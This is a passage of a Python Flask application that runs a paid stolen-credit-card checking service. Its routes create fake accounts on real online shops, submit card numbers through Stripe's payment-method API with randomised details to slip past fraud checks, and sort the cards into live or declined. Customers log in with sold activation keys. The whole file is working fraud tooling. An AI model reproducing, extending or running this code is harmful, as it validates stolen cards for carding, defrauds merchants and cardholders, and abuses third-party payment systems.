                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=12))
        data = {
            'type': 'card',
            'card[number]': cc.replace(' ', ''),
            'card[cvc]': cvc,
            'card[exp_year]': yy if len(yy) == 2 else yy[-2:],
            'card[exp_month]': mm.zfill(2),
            'allow_redisplay': 'unspecified',
            'billing_details[address][postal_code]': str(random.randint(10000, 99999)),
            'billing_details[address][country]': 'US',
            'pasted_fields': 'number',
            'payment_user_agent': 'stripe.js/be0b733d77; stripe-js-v3/be0b733d77; payment-element; deferred-intent',
            'referrer': GALAXY_URL,
            'time_on_page': str(random.randint(30000, 120000)),
            'client_attribution_metadata[client_session_id]': client_session,
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
            'client_attribution_metadata[merchant_integration_version]': '2021',
            'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
            'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
            'key': stripe_key,
            '_stripe_version': '2024-06-20',
        }
        r = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=12)
        resp = r.json()
        if 'id' in resp and resp['id'].startswith('pm_'):
            return resp['id'], None
        elif 'error' in resp:
            return None, resp['error'].get('message', 'Unknown error')
        return None, 'Invalid response'
    except Exception as e:
        return None, str(e)

def galaxy_confirm(sess, pm_id, nonce, ua):
    try:
        headers = {
            'authority': 'galaxysedge.us',
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': GALAXY_URL,
            'referer': f'{GALAXY_URL}/shop/my-account/add-payment-method/',
            'user-agent': ua,
            'x-requested-with': 'XMLHttpRequest',
        }
        data = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': pm_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': nonce,
        }
        r = sess.post(f'{GALAXY_URL}/wp-admin/admin-ajax.php', headers=headers, data=data, timeout=15)
        return r.text
    except Exception as e:
        return str(e)

def process_card_galaxy(card_input):
    parts = card_input.split('|')
    if len(parts) < 4:
        return 'ERROR', 'Invalid format (need: cc|mm|yy|cvc)'
    cc, mm, yy, cvc = [p.strip() for p in parts[:4]]
    cc = cc.replace(' ', '')
    if len(cc) < 13 or len(cc) > 19:
        return 'ERROR', 'Invalid card number length'
    if len(yy) == 4:
        yy = yy[-2:]
    for attempt in range(3):
        try:
            email = gen_email()
            password = ''.join(random.choices(string.ascii_letters + string.digits, k=12)) + '@1'
            ua = get_ua()
            sess = galaxy_create_session()
            if not galaxy_register(sess, email, password, ua):
                if attempt < 2:
                    continue
                return 'ERROR', 'Registration failed'
            nonce = galaxy_get_nonce(sess, ua)
            if not nonce:
                if attempt < 2:
                    continue
                return 'ERROR', 'Failed to get nonce'
            pm_id, stripe_error = galaxy_create_pm(sess, cc, mm, yy, cvc, ua)
            if not pm_id:
                if stripe_error and "incorrect_number" in stripe_error.lower():
                    return 'DECLINED', 'Invalid card number'
                if stripe_error and ("rate" in stripe_error.lower() or "limit" in stripe_error.lower()):
                    if attempt < 2:
                        time.sleep(0.2)
                        continue
                return 'STRIPE_ERROR', stripe_error or 'PM creation failed'
            result = galaxy_confirm(sess, pm_id, nonce, ua)
            status, message = gloogs_parse_response(result)
            if status == 'ERROR' and attempt < 2:
                continue
            return status, message
        except Exception as e:
            if attempt < 2:
                continue
            return 'ERROR', str(e)
    return 'ERROR', 'Max retries exceeded'

def process_card(card_input):
    parts = card_input.split('|')
    if len(parts) < 4:
        return 'ERROR', 'Invalid format (need: cc|mm|yy|cvc)'
    
    cc, mm, yy, cvc = [p.strip() for p in parts[:4]]
    cc = cc.replace(' ', '')
    
    if len(cc) < 13 or len(cc) > 19:
        return 'ERROR', 'Invalid card number length'
    
    if len(yy) == 4:
        yy = yy[-2:]
    
    for attempt in range(3):
        try:
            email = gen_email()
            ua = get_ua()
            sess = create_session_req()
            
            if not register_account(sess, email, ua):
                if attempt < 2:
                    continue
                return 'ERROR', 'Registration failed'
            
            ajax_nonce = get_ajax_nonce(sess, ua)
            if not ajax_nonce:
                if attempt < 2:
                    continue
                return 'ERROR', 'Failed to get nonce'
            
            pm_id, stripe_error = create_payment_method(sess, cc, mm, yy, cvc, ua)
            if not pm_id:
                if stripe_error and "incorrect_number" in stripe_error.lower():
                    return 'DECLINED', 'Invalid card number'
                if stripe_error and ("rate" in stripe_error.lower() or "limit" in stripe_error.lower()):
                    if attempt < 2:
                        time.sleep(0.3)
                        continue
                return 'STRIPE_ERROR', stripe_error or 'PM creation failed'
            
            result = confirm_setup_intent(sess, pm_id, ajax_nonce, ua)
            status, message = parse_response(result)
            
            if status == 'ERROR' and attempt < 2 and ('error occurred' in message.lower() or 'processing' in message.lower()):
                continue
            
            return status, message
            
        except Exception as e:
            if attempt < 2:
                continue
            return 'ERROR', str(e)
    
    return 'ERROR', 'Max retries exceeded'

def get_bin_info(cc):
    try:
        bin_num = cc[:6].replace(' ', '')
        r = requests.get(f'https://bins.antipublic.cc/bins/{bin_num}', timeout=5)
        if r.status_code == 200:
            data = r.json()
            return {
                'brand': data.get('brand', 'N/A'),
                'type': data.get('type', 'N/A'),
                'bank': data.get('bank', 'N/A')[:20] if data.get('bank') else 'N/A',
                'country': data.get('country_name', 'N/A'),
            }
    except:
        pass
    return None

@app.after_request
def add_no_cache(response):
    response.headers['Cache-Control'] = 'no-cache, no-store, must-revalidate'
    response.headers['Pragma'] = 'no-cache'
    response.headers['Expires'] = '0'
    return response

@app.route('/register', methods=['GET', 'POST'])
def register():
    error = None
    success = None
    
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '').strip()
        key = request.form.get('key', '').strip()
        
        if not username or not password or not key:
            error = "All fields are required"
        elif len(username) < 3:
            error = "Username must be at least 3 characters"
        elif len(password) < 4:
            error = "Password must be at least 4 characters"
        else:
            try:
                with get_db_conn() as conn:
                    cur = conn.cursor()
                    
                    cur.execute("SELECT id, duration_seconds, is_used FROM activation_keys WHERE key_code = %s FOR UPDATE", (key,))
                    key_row = cur.fetchone()
                    
                    if not key_row:
                        error = "Invalid activation key"
                    elif key_row[2]:
                        error = "This key has already been used"
                    else:
                        key_id, duration, _ = key_row
                        now = int(time.time())
                        password_hash = hash_password(password)
                        
                        try:
                            cur.execute("""
                                INSERT INTO accounts (username, password_hash, duration_seconds, created_at, is_active)
                                VALUES (%s, %s, %s, %s, TRUE)
                            """, (username, password_hash, duration, now))
                            
                            cur.execute("""
                                UPDATE activation_keys SET is_used = TRUE, used_by = %s, used_at = %s WHERE id = %s
                            """, (username, now, key_id))
                            
                            conn.commit()
                            success = "Account created! You can now login."
                        except psycopg2.IntegrityError:
                            conn.rollback()
                            error = "Username already taken"
                    
                    cur.close()
            except Exception as e:
                if "already taken" not in str(error or ""):
                    error = f"Registration error: {str(e)}"
    
    return render_template_string(REGISTER_PAGE, error=error, success=success)

@app.route('/login', methods=['GET', 'POST'])
def login():
    error = None
    
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '').strip()
        fingerprint = request.form.get('fingerprint', '')
        
        if username and password:
            try:
                with get_db_conn() as conn:
                    cur = conn.cursor()
                    cur.execute("SELECT id, password_hash, duration_seconds, first_login_at, expires_at, device_fingerprint, is_active FROM accounts WHERE username = %s", (username,))
                    row = cur.fetchone()
                    
                    if not row:
                        error = "Invalid username or password"
                    elif not row[6]:
                        error = "Account is disabled"
                    elif not verify_password(password, row[1]):
                        error = "Invalid username or password"
                    else:
                        account_id, _, duration, first_login, expires_at, stored_fp, _ = row
                        now = int(time.time())
                        
                        if first_login is None:
                            expires_at = now + duration
                            cur.execute("UPDATE accounts SET first_login_at = %s, expires_at = %s WHERE id = %s",
                                       (now, expires_at, account_id))
                        elif expires_at and now > expires_at:
                            error = "Account has expired"
                            cur.close()
                            return render_template_string(LOGIN_PAGE, error=error)
                        
                        session_id = ''.join(random.choices(string.ascii_letters + string.digits, k=32))
                        ip = request.remote_addr
                        ua = request.headers.get('User-Agent', '')[:200]
                        
                        cur.execute("INSERT INTO account_sessions (session_id, account_id, fingerprint, ip_address, user_agent, created_at, last_seen, is_active) VALUES (%s, %s, %s, %s, %s, %s, %s, TRUE)",
                                   (session_id, account_id, fingerprint, ip, ua, now, now))
                        conn.commit()
                        
                        session['session_id'] = session_id
                        session['expires_at'] = expires_at
                        session['username'] = username
                        
                        cur.close()
                        return redirect(url_for('index'))
                    
                    cur.close()
            except Exception as e:
                error = f"Database error: {str(e)}"
    
    return render_template_string(LOGIN_PAGE, error=error)

@app.route('/logout')
def logout():
    if 'session_id' in session:
        try:
            with get_db_conn() as conn:
                cur = conn.cursor()
                cur.execute("UPDATE account_sessions SET is_active = FALSE WHERE session_id = %s", (session['session_id'],))
                conn.commit()
                cur.close()
        except:
            pass
    session.clear()
    return redirect(url_for('login'))

@app.route('/session-check')
def session_check():
    return jsonify({'valid': check_session()})

@app.route('/')
@login_required
def index():
    return render_template_string(HTML_TEMPLATE, 
                                  session_expiry=session.get('expires_at', 0),
                                  username=session.get('username', 'Unknown'))

@app.route('/check', methods=['POST'])
@login_required
def check():
    data = request.get_json()
    card = data.get('card', '')
    gate = data.get('gate', 'icc')
    if not card:
        return jsonify({'status': 'ERROR', 'status_text': 'Error', 'message': 'No card provided'})
    cc = card.split('|')[0].replace(' ', '')
    bin_info = get_bin_info(cc)
    
    if gate == 'gloogs':
        status, message = process_card_gloogs(card)
    elif gate == 'galaxy':
        status, message = process_card_galaxy(card)
    elif gate == 'charge1':
        status, message = process_card_charge1(card)
    else:
        status, message = process_card(card)
    
    status_texts = {'CVV_LIVE': 'CVV LIVE', 'CCN_LIVE': 'CCN LIVE', '3DS': '3DS OTP', 'DECLINED': 'Declined', 'ERROR': 'Error', 'STRIPE_ERROR': 'Stripe Error'}
    return jsonify({'status': status, 'status_text': status_texts.get(status, status), 'message': message, 'bin_info': bin_info})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
